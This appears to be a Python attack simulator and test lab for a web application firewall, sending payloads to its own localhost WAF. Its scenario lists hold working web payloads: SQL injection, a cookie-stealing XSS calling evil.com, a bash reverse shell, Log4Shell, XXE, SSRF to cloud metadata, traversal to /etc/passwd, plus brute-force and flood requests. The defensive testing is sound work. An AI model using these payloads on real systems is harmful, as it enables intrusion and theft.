"""
Attack Simulator + live Test Lab.

Sends REAL HTTP attacks to the WAF itself (exactly like an outside attacker would),
each from a different fake attacker IP, then reports what the WAF did.
"""
import json
import os
import random
import secrets
import threading
import time
from concurrent.futures import ThreadPoolExecutor
from urllib.parse import quote

import requests

import config

SIM_TOKEN = secrets.token_hex(16)   # proves a request came from our own simulator
_session = requests.Session()

ATTACKER_IPS = ["45.155.205.233", "185.220.101.47", "103.152.118.20", "91.240.118.172", "194.26.192.64",
                "61.177.172.140", "5.188.206.14", "141.98.11.73", "193.142.146.226", "80.94.95.115",
                "209.141.55.26", "122.194.229.45", "178.128.23.9", "37.139.129.51", "45.95.147.236"]
NORMAL_IPS = ["39.45.112.8", "111.68.101.34", "182.180.54.77", "119.155.23.190", "72.255.7.41", "58.65.170.12"]
BROWSER = "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_2) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"


def _req(label, method="GET", path="/", query="", body="", ctype="", ua=BROWSER):
    return {"label": label, "method": method, "path": path, "query": query, "body": body, "ctype": ctype, "ua": ua}


def scenarios(s):
    sp, pp, lp = s.get("sim_search_path", "/search"), s.get("sim_search_param", "q"), s.get("sim_login_path", "/login")

    def q(label, payload, param=None, path=None):
        return _req(label, "GET", path or sp, f"{param or pp}={quote(payload, safe='')}")

    return {
        "sqli": ("SQL Injection", [
            q("Classic tautology", "' OR '1'='1"),
            q("UNION data theft", "1' UNION SELECT username,password FROM users--"),
            q("Drop table", "'; DROP TABLE users;--"),
            q("Time-based blind", "1' AND SLEEP(5)--"),
            q("Error-based", "1' AND EXTRACTVALUE(1,CONCAT(0x7e,version()))--"),
            _req("Login bypass", "POST", lp, "", "username=admin'--&password=anything", "application/x-www-form-urlencoded"),
            _req("NoSQL login bypass", "POST", lp, "", '{"username": {"$ne": null}, "password": {"$ne": null}}', "application/json"),
        ]),
        "xss": ("Cross-Site Scripting", [
            q("Script tag", "<script>alert('XSS')</script>"),
            q("Cookie stealer", "<img src=x onerror=fetch('//evil.com/?c='+document.cookie)>"),
            q("SVG onload", "<svg/onload=alert(1)>"),
            q("Attribute break-out", "\"><script>alert(1)</script>"),
            q("JavaScript URI", "javascript:alert(document.domain)"),
            q("Details ontoggle", "<details open ontoggle=Function('ale'+'rt(1)')()>"),
        ]),
        "lfi": ("Path Traversal / File Inclusion", [
            q("Read /etc/passwd", "../../../../etc/passwd", "file"),
            q("Windows win.ini", "..\\..\\..\\windows\\win.ini", "file"),
            q("PHP filter wrapper", "php://filter/convert.base64-encode/resource=index.php", "page"),
            q("Null byte trick", "../../../etc/passwd%00.jpg", "file"),
            q("Remote include", "http://evil.com/shell.txt?", "page"),
        ]),
        "cmdi": ("Command Injection", [
            q("Chain with ;", "127.0.0.1; cat /etc/passwd", "host"),
            q("Pipe whoami", "127.0.0.1 | whoami", "host"),
            q("Backticks", "`id`", "host"),
            q("$( ) substitution", "$(uname -a)", "host"),
            q("Reverse shell", "x; bash -i >& /dev/tcp/10.0.0.1/4444 0>&1", "host"),
        ]),
        "ssrf": ("Server-Side Request Forgery", [
            q("AWS metadata", "http://169.254.169.254/latest/meta-data/iam/", "url"),
            q("Localhost admin", "http://127.0.0.1:8080/admin", "url"),
            q("Hex IP trick", "http://0x7f000001/", "url"),
            q("Gopher Redis", "gopher://127.0.0.1:6379/_FLUSHALL", "url"),
        ]),
        "ssti": ("Template Injection / Log4Shell / XXE", [
            q("Jinja math probe", "{{7*7}}", "name"),
            q("Python class walk", "{{''.__class__.__mro__[1].__subclasses__()}}", "name"),
            _req("Log4Shell in User-Agent", "GET", "/", "", "", "", "${jndi:ldap://evil.com/a}"),
            _req("XXE file read", "POST", "/api/xml", "",
                 '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><x>&xxe;</x>', "application/xml"),
        ]),
        "evasion": ("Disguised attacks (AI showcase)", [
            q("Double URL-encoded SQLi", "%2527%2520OR%25201%253D1--"),
            q("Comment-split UNION", "1 UN/**/ION SEL/**/ECT 1,2,3"),
            q("Mixed case", "1 aNd 1=0 UnIoN sElEcT 1,@@version,3"),
            q("Hex-encoded quote", "\\x27\\x20OR\\x20\\x31\\x3D\\x31"),
            q("CharCode XSS", "<script>eval(String.fromCharCode(97,108,101,114,116,40,49,41))</script>"),
            q("HTML entity XSS", "&#60;script&#62;alert(1)&#60;/script&#62;"),
            q("Encoded traversal", "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd", "file"),
            q("Novel tautology", "x' || 'a' LIKE 'a"),
        ]),
        "scanner": ("Scanners & Recon", [
            _req("sqlmap scanner", "GET", sp, f"{pp}=1", ua="sqlmap/1.7.2#stable (https://sqlmap.org)"),
            _req("Nikto scanner", "GET", "/", ua="Mozilla/5.00 (Nikto/2.1.6) (Evasions:None)"),
            _req("Nmap NSE", "GET", "/", ua="Mozilla/5.0 (compatible; Nmap Scripting Engine)"),
            _req(".env secrets probe", "GET", "/.env"),
            _req(".git leak probe", "GET", "/.git/config"),
            _req("phpMyAdmin probe", "GET", "/phpmyadmin/"),
            _req("DB backup probe", "GET", "/backup.sql"),
        ]),
        "bruteforce": ("Brute-force login", [
            _req(f"Password guess #{i + 1}", "POST", lp, "",
                 f"username=admin&password={w}", "application/x-www-form-urlencoded")
            for i, w in enumerate(["123456", "password", "admin", "qwerty", "letmein", "admin123", "welcome",
                                   "iloveyou", "pakistan123", "P@ssw0rd"])
        ]),
        "dos": ("DoS / Flood (60 requests in ~2 s)", [_req(f"Flood #{i + 1}", "GET", "/") for i in range(60)]),
        "normal": ("Normal visitors", [
            _req("Home page", "GET", "/"),
            _req("Search", "GET", sp, f"{pp}=wireless+headphones"),
            _req("Search with apostrophe", "GET", sp, f"{pp}=O%27Neil%27s+cookbook"),
            _req("Search with &", "GET", sp, f"{pp}=Tom+%26+Jerry"),
            _req("Search 'select'", "GET", sp, f"{pp}=select+a+size+from+the+menu"),
            _req("Login (normal)", "POST", lp, "", "username=ali.khan&password=S3cure!Pass%232024", "application/x-www-form-urlencoded"),
            _req("Paging", "GET", "/", "page=2&sort=price"),
            _req("Search C#", "GET", sp, f"{pp}=C%23+programming+book"),
        ]),
    }


def send(r, ip):
    # '#' would be treated as a page fragment and never sent, so encode it like a real attacker would
    query = r["query"].replace("#", "%23")
    url = f"http://127.0.0.1:{config.WAF_PORT}{r['path']}" + (f"?{query}" if query else "")
    headers = {"X-Forwarded-For": ip, "X-Aegis-Sim": SIM_TOKEN}
    if r["ua"]:
        headers["User-Agent"] = r["ua"]
    else:
        headers["User-Agent"] = ""
    if r["ctype"]:
        headers["Content-Type"] = r["ctype"]
    t0 = time.perf_counter()
    try:
        resp = _session.request(r["method"], url, data=r["body"].encode() if r["body"] else None,
                                headers=headers, timeout=20, allow_redirects=False)
        status, eid = resp.status_code, resp.headers.get("X-Aegis-Event")
    except requests.RequestException as e:
        return {**r, "ip": ip, "status": 0, "error": str(e)}
    return {**r, "ip": ip, "status": status, "event_id": int(eid) if eid else None,
            "ms": round((time.perf_counter() - t0) * 1000, 1)}


def _attach_verdicts(results):
    from waf import storage
    for res in results:
        ev = storage.get_event(res["event_id"]) if res.get("event_id") else None
        if ev:
            res.update(action=ev["action"], category=ev["category"], score=ev["score"], ml_prob=ev["ml_prob"],
                       reason="; ".join(m["name"] for m in ev["matches"][:2]))
        else:
            res.setdefault("action", "unknown")
    return results


def run_scenario(name, settings):
    sc = scenarios(settings)
    if name == "campaign":
        out = []
        for key in ("normal", "sqli", "xss", "lfi", "cmdi", "ssrf", "ssti", "evasion", "scanner", "bruteforce"):
            out += run_scenario(key, settings)["results"]
        return {"name": "Full attack campaign", "results": out}
    title, reqs = sc[name]
    if name == "normal":
        results = [send(r, random.choice(NORMAL_IPS)) for r in reqs]
    elif name == "dos":
        ip = random.choice(ATTACKER_IPS)
        with ThreadPoolExecutor(8) as ex:
            results = list(ex.map(lambda r: send(r, ip), reqs))
    else:
        ip = random.choice(ATTACKER_IPS)
        if name in ("sqli", "xss", "evasion", "lfi"):
            # spread over several IPs so auto-ban doesn't hide the individual rule results
            results = [send(r, random.choice(ATTACKER_IPS)) for r in reqs]
        else:
            results = [send(r, ip) for r in reqs]
    return {"name": title, "results": _attach_verdicts(results)}


def custom_request(method, path, query, body, ctype, ua, ip=None):
    r = _req("Custom request", method, path or "/", query or "", body or "", ctype or "", ua if ua is not None else BROWSER)
    return _attach_verdicts([send(r, ip or "198.51.100.77")])[0]


# ------------------------------------------------------------------ live Test Lab
LAB = {"running": False, "progress": 0, "total": 0, "result": None, "started": None}
_lab_lock = threading.Lock()


def lab_file():
    return os.path.join(config.DATA_DIR, "testlab.json")


def load_lab():
    try:
        with open(lab_file()) as f:
            LAB["result"] = json.load(f)
    except (OSError, ValueError):
        pass


def run_lab():
    from tests.payloads import ATTACKS, BENIGN
    with _lab_lock:
        if LAB["running"]:
            return False
        LAB.update(running=True, progress=0, total=len(ATTACKS) + len(BENIGN), started=time.time())

    def job():
        rows = []
        try:
            items = [(it, True) for it in ATTACKS] + [(it, False) for it in BENIGN]
            for i, (it, is_attack) in enumerate(items):
                cat, method, path, query, body, ctype, ua = it
                ip = f"198.51.{100 + i // 250}.{1 + i % 250}"
                res = send(_req(cat, method, path, query, body, ctype, ua), ip)
                res["expected"] = "blocked" if is_attack else "allowed"
                res["category_expected"] = cat
                rows.append(res)
                LAB["progress"] = i + 1
            _attach_verdicts(rows)
            att = [r for r in rows if r["expected"] == "blocked"]
            ben = [r for r in rows if r["expected"] == "allowed"]
            by_cat = {}
            for r in att:
                c = by_cat.setdefault(r["category_expected"], {"detected": 0, "total": 0})
                c["total"] += 1
                c["detected"] += int(r.get("action") in ("blocked", "monitored"))
            detected = sum(v["detected"] for v in by_cat.values())
            fp = sum(1 for r in ben if r.get("action") in ("blocked", "monitored"))
            result = {
                "finished": time.time(), "duration": round(time.time() - LAB["started"], 1),
                "attacks": len(att), "detected": detected,
                "detection_rate": round(100 * detected / max(1, len(att)), 1),
                "benign": len(ben), "false_positives": fp,
                "false_positive_rate": round(100 * fp / max(1, len(ben)), 1),
                "by_category": by_cat,
                "rows": [{k: r.get(k) for k in ("label", "method", "path", "query", "body", "ua", "expected", "action",
                                                 "category", "score", "ml_prob", "status", "event_id", "ms")} for r in rows],
            }
            LAB["result"] = result
            os.makedirs(config.DATA_DIR, exist_ok=True)
            with open(lab_file(), "w") as f:
                json.dump(result, f)
        finally:
            LAB["running"] = False

    threading.Thread(target=job, daemon=True).start()
    return True
